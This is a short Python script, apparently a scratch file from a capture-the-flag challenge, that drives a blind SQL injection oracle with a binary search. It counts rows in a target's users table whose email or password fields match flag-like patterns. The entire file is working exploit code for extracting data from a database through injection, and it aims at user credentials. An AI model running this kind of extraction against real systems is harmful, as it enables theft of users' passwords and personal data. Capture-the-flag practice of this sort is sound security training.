import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def o(c):
    r=S.oracle(c); time.sleep(0.45); return r
def count(cond, hi=20000):
    lo=0
    while lo<hi:
        mid=(lo+hi)//2
        if o(f"({cond})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
tests=[
 ("email LIKE %bypass{%", "SELECT count(*) FROM users WHERE email LIKE '%bypass{%'"),
 ("email any brace", "SELECT count(*) FROM users WHERE email LIKE '%{%'"),
 ("password LIKE %bypass%", "SELECT count(*) FROM users WHERE password LIKE '%bypass%'"),
 ("password any brace", "SELECT count(*) FROM users WHERE password LIKE '%{%'"),
 ("email GLOB *[A-Z]*", "SELECT count(*) FROM users WHERE email GLOB '*[A-Z]*'"),
 ("password GLOB *BYPASS*", "SELECT count(*) FROM users WHERE password GLOB '*BYPASS*'"),
 ("email GLOB *[0-9a-f]*? no", "SELECT count(*) FROM users WHERE email LIKE '%room%'"),
]
for name,q in tests[:6]:
    print(name,"=",count(q),flush=True)
